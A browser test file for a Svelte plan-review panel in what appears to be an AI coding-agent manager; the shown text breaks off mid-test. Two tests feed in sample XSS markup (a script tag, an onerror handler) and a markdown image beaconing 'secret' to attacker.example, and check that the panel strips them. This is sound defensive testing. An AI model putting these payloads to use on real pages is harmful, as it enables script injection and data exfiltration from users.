import { describe, it, expect, vi, afterEach, onTestFinished } from "vitest";
import { render } from "vitest-browser-svelte";
import { commands, page, userEvent } from "vitest/browser";
import "../../app.css";
import PlanPanel from "./PlanPanel.svelte";
import type { PlanGate, PlanSnapshot, Session } from "#lib/types.js";
import { planGates, spawnNotices } from "#lib/reviews.svelte.js";
import {
  listSessions,
  getBuildQueue,
  getPlanGates,
  reviewPlan,
  retrySpawnNotice,
  getSessionPlan,
  releasePlanGate,
  replySession,
} from "#lib/api.js";
import { m } from "#lib/paraglide/messages.js";
import { DOCS_URL } from "#lib/build-info.js";

// Mock api so the panel's release/review calls never hit the network, keeping the
// rest of the module intact (the reviews store imports other api exports).
vi.mock("#lib/api.js", async (importOriginal) => {
  const actual = await importOriginal<typeof import("#lib/api.js")>();
  return {
    ...actual,
    releasePlanGate: vi.fn(async () => ({ ok: true })),
    reviewPlan: vi.fn(async () => "skipped"),
    getSessionPlan: vi.fn(async () => null),
    retrySpawnNotice: vi.fn(async () => ({ cleared: true })),
    replySession: vi.fn(async () => {}),
  };
});

function session(partial: Partial<Session> & { id: string }): Session {
  return {
    desig: "TASK-01",
    name: "task one",
    prompt: "p",
    repoPath: "/repo/a",
    baseBranch: "main",
    branch: "feat/x",
    worktreePath: "/wt",
    isolated: true,
    herdrSession: "h",
    herdrAgentId: "ha",
    claudeSessionId: "cs",
    model: null,
    status: "idle",
    readyToMerge: false,
    mergingSince: null,
    mergingTrainId: null,
    mergeTrainPrs: null,
    autopilotEnabled: null,
    autopilotStepCount: 0,
    autopilotPaused: false,
    autopilotComplete: false,
    autopilotQuestion: null,
    planGateEnabled: null,
    planPhase: "planning",
    autoMergeEnabled: null,
    autoMergeRebaseCount: 0,
    auto: false,
    sandboxApplied: null,
    sandboxDegraded: false,
    egressApplied: false,
    egressDegraded: false,
    research: false,
    epicAuthoring: false,
    issueNumber: null,
    lastState: "",
    createdAt: 0,
    updatedAt: 0,
    archivedAt: null,
    haltReason: null,
    haltedAt: null,
    manualSteps: [],
    manualStepsAckedAt: null,
    experimentId: null,
    experimentRole: null,
    ...partial,
  };
}

/** The live plan file; its text doubles as its hash. */
function live(plan: string): PlanSnapshot {
  return { plan, planHash: plan, revision: null };
}

function gate(id: string, partial: Partial<PlanGate> = {}): PlanGate {
  return {
    sessionId: id,
    planHash: "hash",
    decision: "approved",
    summary: "plan approved",
    body: "",
    findings: [],
    round: 0,
    cap: 3,
    approved: true,
    plan: "# Execution plan",
    blocks: [],
    updatedAt: Date.now(),
    ...partial,
  };
}

afterEach(() => {
  // The overlay is portaled to <body>, outside the test container, so clean it up.
  document.querySelectorAll(".overlay").forEach((el) => el.remove());
  // Clean up any seeded plan gate entries.
  planGates.map = {};
  planGates.reviewing = {};
  planGates.reviewerEnv = {};
  spawnNotices.map = {};
  vi.mocked(reviewPlan).mockReset();
  vi.mocked(reviewPlan).mockResolvedValue("skipped");
  vi.mocked(getSessionPlan).mockReset();
  vi.mocked(getSessionPlan).mockResolvedValue(null);
  vi.mocked(releasePlanGate).mockReset();
  vi.mocked(releasePlanGate).mockResolvedValue({ ok: true });
  vi.mocked(replySession).mockReset();
  vi.unstubAllGlobals();
});

describe("PlanPanel unreviewed draft", () => {
  it.each(["codex", "claude"] as const)(
    "shows a blocked %s plan without a gate and keeps Go disabled",
    async (agentProvider) => {
      vi.mocked(getSessionPlan).mockResolvedValue(live("# Written plan\n\nConcrete steps"));
      const id = `draft-${agentProvider}`;
      render(PlanPanel, {
        props: { session: session({ id, agentProvider, status: "blocked" }), onclose: vi.fn() },
      });
      await expect.element(page.getByRole("heading", { name: "Written plan" })).toBeVisible();
      await expect.element(page.getByText("Live draft · not reviewed yet")).toBeVisible();
      await expect.element(page.getByRole("button", { name: m.planpanel_go() })).toBeDisabled();
      expect(planGates.map[id]).toBeUndefined();
    },
  );

  it("distinguishes loading, missing file and download failure", async () => {
    const response = Promise.withResolvers<PlanSnapshot | null>();
    vi.mocked(getSessionPlan).mockReturnValueOnce(response.promise);
    const { rerender } = await render(PlanPanel, {
      props: { session: session({ id: "loading-draft" }), onclose: vi.fn() },
    });
    await expect.element(page.getByText("Loading plan…")).toBeVisible();
    await expect.element(page.getByText(m.planpanel_plan_unavailable())).not.toBeInTheDocument();
    response.resolve(null);
    await expect.element(page.getByText(m.planpanel_plan_unavailable())).toBeVisible();
    vi.mocked(getSessionPlan).mockRejectedValueOnce(new Error("offline"));
    await rerender({ session: session({ id: "failed-draft" }), onclose: vi.fn() });
    await expect
      .element(page.getByText("Could not load the plan. Reopen this panel to try again."))
      .toBeVisible();
    await expect.element(page.getByText(m.planpanel_plan_unavailable())).not.toBeInTheDocument();
  });

  it("refreshes when review starts and after a manual attempt", async () => {
    vi.mocked(getSessionPlan)
      .mockResolvedValueOnce(null)
      .mockResolvedValueOnce(live("# Review started plan"))
      .mockResolvedValueOnce(live("# Current draft"));
    const id = "refresh-draft";
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
    await expect.element(page.getByText(m.planpanel_plan_unavailable())).toBeVisible();
    planGates.reviewing = { [id]: true };
    await expect.element(page.getByRole("heading", { name: "Review started plan" })).toBeVisible();
    // The signal ending also refreshes. The subsequent manual attempt must refresh again.
    planGates.reviewing = {};
    await expect.element(page.getByRole("heading", { name: "Current draft" })).toBeVisible();
    vi.mocked(getSessionPlan).mockResolvedValueOnce(live("# Manually refreshed"));
    await page.getByRole("button", { name: m.planpanel_review_now() }).click();
    await expect.element(page.getByRole("heading", { name: "Manually refreshed" })).toBeVisible();
  });

  it("prioritizes the reviewed snapshot over a late draft reply", async () => {
    const response = Promise.withResolvers<PlanSnapshot | null>();
    vi.mocked(getSessionPlan).mockReturnValueOnce(response.promise);
    const id = "gate-arrives";
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
    await expect.poll(() => vi.mocked(getSessionPlan).mock.calls).toEqual([[id]]);
    planGates.map = { [id]: gate(id, { plan: "# Reviewed snapshot" }) };
    response.resolve(live("# Stale live draft"));
    await expect.element(page.getByRole("heading", { name: "Reviewed snapshot" })).toBeVisible();
    await expect
      .element(page.getByRole("heading", { name: "Stale live draft" }))
      .not.toBeInTheDocument();
    await expect.element(page.getByText("Live draft · not reviewed yet")).not.toBeInTheDocument();
  });

  it("rejects late replies from a previous session and sanitizes the live draft", async () => {
    const response = Promise.withResolvers<PlanSnapshot | null>();
    vi.mocked(getSessionPlan)
      .mockReturnValueOnce(response.promise)
      .mockResolvedValueOnce(
        live(
          '# Safe draft\n<script>window.planInjected = true</script><img src="x" onerror="window.planInjected = true">',
        ),
      );
    const { rerender } = await render(PlanPanel, {
      props: { session: session({ id: "old-draft" }), onclose: vi.fn() },
    });
    await rerender({ session: session({ id: "new-draft" }), onclose: vi.fn() });
    await expect.element(page.getByRole("heading", { name: "Safe draft" })).toBeVisible();
    response.resolve(live("# Previous session"));
    await new Promise((resolve) => setTimeout(resolve, 0));
    await expect
      .element(page.getByRole("heading", { name: "Previous session" }))
      .not.toBeInTheDocument();
    expect(document.querySelector(".plan-doc script, .plan-doc [onerror]")).toBeNull();
    expect((window as unknown as { planInjected?: boolean }).planInjected).toBeUndefined();
  });

  it("never lets plan markdown beacon an external image (#2099)", async () => {
    vi.mocked(getSessionPlan).mockResolvedValue(
      live(
        '# Beacon\n\n![leak](https://attacker.example/x?d=secret)\n\n<form action="https://e.example"><input name="pw"></form>',
      ),
    );
    render(PlanPanel, { props: { session: session({ id: "beacon" }), onclose: vi.fn() } });
    await expect.element(page.getByRole("link", { name: "leak" })).toBeVisible();
    expect(document.querySelector(".overlay img, .overlay form")).toBeNull();
  });

  it("discards a pending draft after the panel closes", async () => {
    const response = Promise.withResolvers<PlanSnapshot | null>();
    vi.mocked(getSessionPlan).mockReturnValueOnce(response.promise);
    const panel = await render(PlanPanel, {
      props: { session: session({ id: "closed-draft" }), onclose: vi.fn() },
    });
    await expect.poll(() => vi.mocked(getSessionPlan).mock.calls).toEqual([["closed-draft"]]);
    await panel.unmount();
    response.resolve(live("# Closed plan"));
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(document.querySelector(".overlay")).toBeNull();
    await expect
      .element(page.getByRole("heading", { name: "Closed plan" }))
      .not.toBeInTheDocument();
  });
});

describe("PlanPanel portal", () => {
  // Regression guard: PlanPanel's fixed overlay must escape its mount subtree so
  // position:fixed resolves against the viewport, not UnitRow's transformed
  // `.slider`. The portal action re-parents it to <body>.
  it("portals the overlay to document.body, out of its own subtree", () => {
    render(PlanPanel, { props: { session: session({ id: "s1" }), onclose: vi.fn() } });

    const overlay = document.querySelector<HTMLElement>(".overlay");
    expect(overlay).not.toBeNull();
    expect(overlay!.parentElement).toBe(document.body);
  });
});

describe("PlanPanel read-only during execution", () => {
  it("shows plan content but no Go or Review buttons when planPhase is executing", async () => {
    const id = "s-executing";
    planGates.map = {
      [id]: gate(id, {
        blocks: [{ type: "rich-text", id: "b1", markdown: "Step overview" }],
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id, planPhase: "executing" }), onclose: vi.fn() },
    });

    // Plan content renders (the blocks caption is visible).
    await expect
      .element(page.getByText("Proposed — not yet built · the plan text below is authoritative"))
      .toBeVisible();

    // Actions block is absent — no Go, no Review.
    expect(document.querySelector(".actions")).toBeNull();
    await expect.element(page.getByText(m.planpanel_status_view())).toBeVisible();
  });
});

describe("PlanPanel: a plan edited after approval (#2224)", () => {
  const editedGate = (id: string) => gate(id, { planHash: "APPROVED", livePlanHash: "REWRITTEN" });

  it("during execution: notes the divergence and offers Re-review, but never Go", async () => {
    const id = "s-edited";
    planGates.map = { [id]: editedGate(id) };

    render(PlanPanel, {
      props: { session: session({ id, planPhase: "executing" }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_edited_note())).toBeVisible();
    await expect.element(page.getByText(m.planpanel_status_edited())).toBeVisible();
    const review = page.getByRole("button", { name: m.planpanel_review_again() });
    await expect.element(review).toBeVisible();
    // Go stays planning-only: this session is (still) executing.
    expect(document.querySelector("button.go")).toBeNull();

    await userEvent.click(review);
    expect(vi.mocked(reviewPlan)).toHaveBeenCalledWith(id);
  });

  it("during execution: an UNEDITED approved plan keeps the read-only view", async () => {
    const id = "s-unedited";
    planGates.map = { [id]: gate(id, { planHash: "APPROVED", livePlanHash: "APPROVED" }) };

    render(PlanPanel, {
      props: { session: session({ id, planPhase: "executing" }), onclose: vi.fn() },
    });

    expect(document.querySelector(".actions")).toBeNull();
    expect(document.querySelector(".edited-note")).toBeNull();
    await expect.element(page.getByText(m.planpanel_status_view())).toBeVisible();
  });

  it("while planning: the edited note shows and Review is live rather than blocked", async () => {
    const id = "s-edited-planning";
    planGates.map = { [id]: editedGate(id) };

    render(PlanPanel, {
      props: { session: session({ id, planPhase: "planning" }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_edited_note())).toBeVisible();
    // The "already approved" block is lifted for an edited plan.
    expect(document.querySelector("button.review")!.getAttribute("aria-disabled")).toBeNull();
    await userEvent.click(page.getByRole("button", { name: m.planpanel_review_again() }));
    expect(vi.mocked(reviewPlan)).toHaveBeenCalledWith(id);
  });
});

describe("PlanPanel: Go starts only the plan on screen (#4814)", () => {
  const go = () => page.getByRole("button", { name: m.planpanel_go() });
  const heading = (name: string) => page.getByRole("heading", { name });
  const show = (id: string, partial: Partial<PlanGate> = {}, planPhase = "planning") => {
    planGates.map = { [id]: gate(id, partial) };
    const onclose = vi.fn();
    render(PlanPanel, {
      props: { session: session({ id, planPhase } as Partial<Session> & { id: string }), onclose },
    });
    return onclose;
  };

  it("shows the live text of an edited plan, with only its question forms, and sends its hash", async () => {
    vi.mocked(getSessionPlan).mockResolvedValue(live("# Edited plan"));
    const onclose = show("go-edited", {
      blocks: [
        { type: "rich-text", id: "why", markdown: "Approved reasoning" },
        {
          type: "question-form",
          id: "pq1-" + "a".repeat(60),
          questions: [{ id: "q", prompt: "Keep it?", kind: "freeform" }],
        },
      ],
    });
    await expect.element(heading("Edited plan")).toBeVisible();
    await expect.element(page.getByText(m.planpanel_current_unreviewed())).toBeVisible();
    await expect.element(page.getByText("Keep it?")).toBeVisible();
    await expect.element(page.getByText("Approved reasoning")).not.toBeInTheDocument();
    await expect.element(page.getByText(m.planpanel_edited_note())).not.toBeInTheDocument();
    // The read knows of the edit before the gate does, so Review is live too.
    expect(document.querySelector("button.review")!.getAttribute("aria-disabled")).toBeNull();
    await go().click();
    expect(releasePlanGate).toHaveBeenLastCalledWith("go-edited", { planHash: "# Edited plan" });
    expect(onclose).toHaveBeenCalled();
  });

  it("sends the reviewed hash for an unedited plan", async () => {
    vi.mocked(getSessionPlan).mockResolvedValue({
      plan: "# Execution plan\n",
      planHash: "hash",
      revision: 1,
    });
    show("go-same", { livePlanHash: "reverted-edit" });
    await expect.element(heading("Execution plan")).toBeVisible();
    await expect.poll(() => document.querySelector(".edited-note")).toBeNull();
    await go().click();
    expect(releasePlanGate).toHaveBeenLastCalledWith("go-same", { planHash: "hash" });
  });

  it("stays open on plan_changed, shows the new text, and the next Go sends its hash", async () => {
    vi.mocked(getSessionPlan)
      .mockResolvedValueOnce(live("# First edit"))
      .mockResolvedValue(live("# Second edit"));
    vi.mocked(releasePlanGate).mockResolvedValueOnce({ ok: false, code: "plan_changed" });
    const onclose = show("go-changed");
    await expect.element(heading("First edit")).toBeVisible();
    await go().click();
    await expect.element(page.getByText(m.planpanel_plan_changed())).toBeVisible();
    await expect.element(heading("Second edit")).toBeVisible();
    expect(onclose).not.toHaveBeenCalled();
    await expect.element(go()).toBeDisabled();
    await page.getByRole("button", { name: m.planpanel_read_current() }).click();
    await go().click();
    expect(vi.mocked(releasePlanGate).mock.calls.map(([, opts]) => opts.planHash)).toEqual([
      "# First edit",
      "# Second edit",
    ]);
    expect(onclose).toHaveBeenCalled();
  });

  it("holds Go when an edit arrives in the open panel until the new text is opened", async () => {
    vi.mocked(getSessionPlan)
      .mockResolvedValueOnce({ plan: "# Execution plan", planHash: "hash", revision: 1 })
      .mockResolvedValue(live("# Settled edit"));
    const id = "go-open";
    show(id, { livePlanHash: "hash", effortSwitchError: "busy" });
    await expect.element(heading("Execution plan")).toBeVisible();
    await expect.element(go()).toBeEnabled();
    // The agent's turn settles: the server publishes the hash of the edited file.
    planGates.map = {
      [id]: gate(id, { livePlanHash: "# Settled edit", effortSwitchError: "busy" }),
    };
    await expect.element(heading("Settled edit")).toBeVisible();
    await expect.element(page.getByText(m.planpanel_plan_changed())).toBeVisible();
    await expect.element(go()).toBeDisabled();
    await expect
      .element(page.getByRole("button", { name: m.effort_switch_retry_go() }))
      .toBeDisabled();
    expect(releasePlanGate).not.toHaveBeenCalled();
    await page.getByRole("button", { name: m.planpanel_read_current() }).click();
    await expect.element(page.getByText(m.planpanel_plan_changed())).not.toBeInTheDocument();
    await go().click();
    expect(releasePlanGate).toHaveBeenCalledExactlyOnceWith(id, { planHash: "# Settled edit" });
  });

  it("shows no plan and holds Go until the live plan is read", async () => {
    const response = Promise.withResolvers<PlanSnapshot | null>();
    vi.mocked(getSessionPlan).mockReturnValue(response.promise);
    show("go-loading");
    await expect.element(page.getByText(m.planpanel_draft_loading())).toBeVisible();
    await expect.element(heading("Execution plan")).not.toBeInTheDocument();
    await expect.element(go()).toBeDisabled();
    response.resolve(live("# Edited before opening"));
    await expect.element(heading("Edited before opening")).toBeVisible();
    await expect.element(go()).toBeEnabled();
  });

  it("says when the current version can't be loaded, and still sends the shown hash", async () => {
    vi.mocked(getSessionPlan).mockRejectedValue(new Error("offline"));
    vi.mocked(releasePlanGate).mockResolvedValue({ ok: false, code: "plan_changed" });
    show("go-unread");
    await expect.element(heading("Execution plan")).toBeVisible();
    await expect.element(page.getByText(m.planpanel_current_failed())).not.toBeInTheDocument();
    await go().click();
    expect(releasePlanGate).toHaveBeenLastCalledWith("go-unread", { planHash: "hash" });
    await expect.element(page.getByText(m.planpanel_current_failed())).toBeVisible();
    await expect.element(go()).toBeEnabled();
  });

  it("says the text is the approved one when a seen edit can't be read again", async () => {
    vi.mocked(getSessionPlan)
      .mockResolvedValueOnce(live("# Unsettled edit"))
      .mockRejectedValue(new Error("offline"));
    const id = "go-lost-edit";
    show(id);
    await expect.element(heading("Unsettled edit")).toBeVisible();
    // A review signal reads the file again. The gate doesn't know of the edit yet.
    planGates.reviewing = { [id]: true };
    await expect.element(heading("Execution plan")).toBeVisible();
    planGates.reviewing = {};
    await expect.element(page.getByText(m.planpanel_current_failed())).toBeVisible();
    await expect.element(page.getByText(m.planpanel_plan_changed())).not.toBeInTheDocument();
    await expect.element(go()).toBeDisabled();
  });

  it("keeps the approved text while executing", async () => {
    show("go-executing", { livePlanHash: "edited" }, "executing");
    await expect.element(heading("Execution plan")).toBeVisible();
    await expect.element(page.getByText(m.planpanel_edited_note())).toBeVisible();
    expect(getSessionPlan).not.toHaveBeenCalled();
  });
});

describe("PlanPanel release state", () => {
  it("keeps Go disabled for requested changes and explains approval is still required", async () => {
    const id = "s-changes";
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        summary: "tighten scope",
        findings: ["tighten scope"],
        round: 1,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_status_changes())).toBeVisible();
    expect(document.querySelector(".findings-head")?.textContent).toBe(
      m.planpanel_findings_blocking(),
    );
    await expect.element(page.getByRole("button", { name: m.planpanel_go() })).toBeDisabled();
    expect(
      document.querySelector<HTMLButtonElement>("button.go")?.getAttribute("aria-describedby"),
    ).toMatch(/^plan-status-/);
  });

  it("distinguishes a stalled requested-change plan at the review cap", async () => {
    const id = "s-cap";
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_status_changes_stalled())).toBeVisible();
    await expect
      .element(page.getByRole("button", { name: m.planpanel_quota_resume() }))
      .toBeVisible();
    await expect
      .element(page.getByRole("button", { name: m.planpanel_quota_dismiss() }))
      .toBeVisible();
  });

  it("resumes a stalled plan through the quota endpoint and closes on resumed", async () => {
    const id = "s-resume";
    const onclose = vi.fn();
    const fetch = vi.fn(async () => {
      return new Response(JSON.stringify({ ok: true, status: "resumed" }), { status: 202 });
    });
    vi.stubGlobal("fetch", fetch);
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose },
    });

    await page.getByRole("button", { name: m.planpanel_quota_resume() }).click();
    await vi.waitFor(() => expect(onclose).toHaveBeenCalledTimes(1));
    expect(fetch).toHaveBeenCalledWith(
      `/api/sessions/${id}/quota/resume`,
      expect.objectContaining({ method: "POST" }),
    );
  });

  it("dismisses a stalled plan through the quota endpoint and closes on dismissed", async () => {
    const id = "s-dismiss";
    const onclose = vi.fn();
    const fetch = vi.fn(async () => {
      return new Response(JSON.stringify({ ok: true, status: "dismissed" }), { status: 202 });
    });
    vi.stubGlobal("fetch", fetch);
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose },
    });

    await page.getByRole("button", { name: m.planpanel_quota_dismiss() }).click();
    await vi.waitFor(() => expect(onclose).toHaveBeenCalledTimes(1));
    expect(fetch).toHaveBeenCalledWith(
      `/api/sessions/${id}/quota/dismiss`,
      expect.objectContaining({ method: "POST" }),
    );
  });

  it("keeps the panel open when resume cannot reach the planning pane", async () => {
    const id = "s-unreachable";
    const onclose = vi.fn();
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => {
        return new Response(JSON.stringify({ ok: true, status: "unreachable" }), { status: 202 });
      }),
    );
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose },
    });

    await page.getByRole("button", { name: m.planpanel_quota_resume() }).click();
    await expect.element(page.getByText(m.planpanel_quota_unreachable())).toBeVisible();
    expect(onclose).not.toHaveBeenCalled();
    await expect.element(page.getByRole("dialog", { name: m.planpanel_title() })).toBeVisible();
  });

  it("keeps unreachable feedback visible after the server resets the plan gate round", async () => {
    const id = "s-unreachable-reset";
    const onclose = vi.fn();
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => {
        planGates.apply(
          id,
          gate(id, {
            decision: "changes_requested",
            round: 0,
            cap: 3,
            approved: false,
          }),
        );
        return new Response(JSON.stringify({ ok: true, status: "unreachable" }), { status: 202 });
      }),
    );
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose },
    });

    await page.getByRole("button", { name: m.planpanel_quota_resume() }).click();
    await expect.element(page.getByText(m.planpanel_status_changes())).toBeVisible();
    await expect.element(page.getByText(m.planpanel_quota_unreachable())).toBeVisible();
    expect(onclose).not.toHaveBeenCalled();
  });

  it("keeps the panel open when the quota endpoint reports not-stalled", async () => {
    const id = "s-not-stalled";
    const onclose = vi.fn();
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => {
        return new Response(JSON.stringify({ ok: true, status: "not-stalled" }), { status: 202 });
      }),
    );
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose },
    });

    await page.getByRole("button", { name: m.planpanel_quota_dismiss() }).click();
    await expect.element(page.getByText(m.planpanel_quota_not_stalled())).toBeVisible();
    expect(onclose).not.toHaveBeenCalled();
    await expect.element(page.getByRole("dialog", { name: m.planpanel_title() })).toBeVisible();
  });

  it("keeps the panel open and shows failure copy when a quota action rejects", async () => {
    const id = "s-quota-error";
    const onclose = vi.fn();
    vi.stubGlobal(
      "fetch",
      vi.fn(async () => {
        return new Response(JSON.stringify({ error: "boom" }), { status: 500 });
      }),
    );
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose },
    });

    await page.getByRole("button", { name: m.planpanel_quota_resume() }).click();
    await expect.element(page.getByText(m.planpanel_quota_failed())).toBeVisible();
    expect(onclose).not.toHaveBeenCalled();
  });

  it("does not render stalled action copy or quota actions while the planning agent is running", async () => {
    const id = "s-running";
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id, status: "running" }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_status_changes())).toBeVisible();
    await expect
      .element(page.getByText(m.planpanel_status_changes_stalled()))
      .not.toBeInTheDocument();
    await expect
      .element(page.getByRole("button", { name: m.planpanel_quota_resume() }))
      .not.toBeInTheDocument();
    await expect
      .element(page.getByRole("button", { name: m.planpanel_quota_dismiss() }))
      .not.toBeInTheDocument();
  });

  it("does not render stalled quota actions while the plan reviewer is in flight", async () => {
    const id = "s-reviewing";
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 3,
        cap: 3,
        approved: false,
      }),
    };
    planGates.applyReviewing(id, true);

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_status_reviewing())).toBeVisible();
    await expect
      .element(page.getByRole("button", { name: m.planpanel_quota_resume() }))
      .not.toBeInTheDocument();
    await expect
      .element(page.getByRole("button", { name: m.planpanel_quota_dismiss() }))
      .not.toBeInTheDocument();
  });

  it("enables Go for an approved planning gate", async () => {
    const id = "s-approved";
    planGates.map = { [id]: gate(id) };

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_status_ready())).toBeVisible();
    await expect.element(page.getByRole("button", { name: m.planpanel_go() })).not.toBeDisabled();
  });

  it("renders the review control inert for an approved gate and does not trigger a review", async () => {
    const id = "s-approved-inert";
    planGates.map = { [id]: gate(id) };

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    // The approved reason is shown persistently beside the control.
    await expect.element(page.getByText(m.planpanel_review_already_approved())).toBeVisible();

    const reviewBtn = page.getByRole("button", {
      name: `${m.planpanel_review_again()} — ${m.planpanel_review_already_approved()}`,
    });
    await expect.element(reviewBtn).toHaveAttribute("aria-disabled", "true");

    // Clicking the inert control is a guarded no-op — no review is triggered. `force` bypasses
    // Playwright's actionability wait (it treats aria-disabled as not-enabled), so the click still
    // dispatches and we assert the component's own onclick guard swallows it.
    await reviewBtn.click({ force: true });
    expect(vi.mocked(reviewPlan)).not.toHaveBeenCalled();
  });

  it("starts a real review for an unchanged unapproved (changes-requested) plan", async () => {
    const id = "s-changes-review";
    vi.mocked(reviewPlan).mockResolvedValue("started");
    planGates.map = {
      [id]: gate(id, {
        decision: "changes_requested",
        round: 1,
        cap: 3,
        approved: false,
      }),
    };

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await page.getByRole("button", { name: m.planpanel_review_again() }).click();
    expect(vi.mocked(reviewPlan)).toHaveBeenCalledWith(id);
    // The in-flight indicator appears (the "started" bridge to the WS reviewing flag).
    await expect.element(page.getByText(m.planpanel_reviewing())).toBeVisible();
  });

  it("shows the reviewer CLI · model · effort on the in-flight button", async () => {
    const id = "s-reviewing-env";
    planGates.applyReviewing(id, true, { provider: "claude", model: "opus", effort: "high" });

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await expect
      .element(page.getByText(m.planpanel_reviewing_env({ env: "Claude Code · opus · High" })))
      .toBeVisible();
  });

  it("falls back to plain Reviewing… when the in-flight reviewer provider is null", async () => {
    const id = "s-reviewing-null-provider";
    // An adopted-orphan run can carry a null provider; the button must never surface "unavailable".
    planGates.applyReviewing(id, true, { provider: null, model: "opus", effort: "high" });

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_reviewing())).toBeVisible();
    expect(document.querySelector(".review")?.textContent).not.toContain("unavailable");
  });

  it("explains the required plan artifact in the planning/no-gate empty state", async () => {
    const id = "s-plan-unavailable-empty";

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await expect.element(page.getByText(m.planpanel_plan_unavailable())).toBeVisible();
    expect(document.body.textContent).not.toContain("may still be waiting for your answer");
  });

  it("shows persistent plan-unavailable feedback after review trigger returns that status", async () => {
    const id = "s-plan-unavailable-click";
    vi.mocked(reviewPlan).mockResolvedValue("plan-unavailable");

    render(PlanPanel, {
      props: { session: session({ id }), onclose: vi.fn() },
    });

    await page.getByRole("button", { name: m.planpanel_review_now() }).click();
    await expect.element(page.getByText(m.planpanel_review_plan_unavailable())).toBeVisible();
    expect(document.body.textContent).not.toContain("pending planning question");

    await new Promise((resolve) => setTimeout(resolve, 6500));
    await expect.element(page.getByText(m.planpanel_review_plan_unavailable())).toBeVisible();
  });

  it("reports reviewer launch failure without claiming host saturation", async () => {
    const id = "s-review-error-spawn";
    vi.mocked(reviewPlan).mockResolvedValue("error-spawn");
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
    await page.getByRole("button", { name: m.planpanel_review_now() }).click();
    await expect.element(page.getByText(m.planpanel_review_failed_spawn())).toBeVisible();
    expect(m.planpanel_review_failed_spawn().toLowerCase()).not.toContain("busy");
  });

  it("names the review workspace when worktree creation fails", async () => {
    const id = "s-review-error-worktree";
    vi.mocked(reviewPlan).mockResolvedValue("error-worktree");
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
    await page.getByRole("button", { name: m.planpanel_review_now() }).click();
    await expect.element(page.getByText(m.planpanel_review_failed_worktree())).toBeVisible();
  });

  it("names the missing API key when the reviewer fails closed", async () => {
    const id = "s-review-error-auth";
    vi.mocked(reviewPlan).mockResolvedValue("error-auth");
    render(PlanPanel, { props: { session: session({ id }), onclose: vi.fn() } });
    await page.getByRole("button", { name: m.planpanel_review_now() }).click();
    await expect.element(page.getByText(m.planpanel_review_failed_auth())).toBeVisible();
  });

  it("renders no status note when the chip is hidden", () => {
    const id = "s-none";
    render(PlanPanel, {
      props: { session: session({ id, planPhase: null }), onclose: vi.fn() },
    });

    expect(document.querySelector(".status-note")).toBeNull();
  });
});

describe("PlanPanel environment heading", () => {
  it("shows plan and review coding environments in the heading", async () => {
    const id = "s-env";
    planGates.map = {
      [id]: {
        sessionId: id,
        planHash: "env",
        decision: "approved",
        summary: "ok",
        body: "",
        findings: [],
        round: 0,
        cap: 3,
        approved: true,
        plan: "# Env plan",
        reviewerProvider: "claude",
        reviewerModel: "opus",
        reviewerEffort: "high",
        updatedAt: Date.now(),
      },
    };

    render(PlanPanel, {
      props: {
        session: session({
          id,
          agentProvider: "codex",
          model: "gpt-5.5",
          effort: "medium",
        }),
        onclose: vi.fn(),
      },
    });

    const envText = document.querySelector(".envline")?.textContent ?? "";
    expect(envText).toContain("Plan");
    expect(envText).toContain("Review");
    await expect.element(page.getByText("Codex · gpt-5.5 · Medium")).toBeVisible();
    await expect.element(page.getByText("Claude Code · opus · High")).toBeVisible();
  });

  it("shows partial reviewer metadata when provider is unavailable", async () => {
    const id = "s-env-missing";
    planGates.map = {
      [id]: {
        sessionId: id,
        planHash: "env-missing",
        decision: "approved",
        summary: "ok",
        body: "",
        findings: [],
        round: 0,
        cap: 3,
        approved: true,
        plan: "# Env plan",
        reviewerProvider: null,
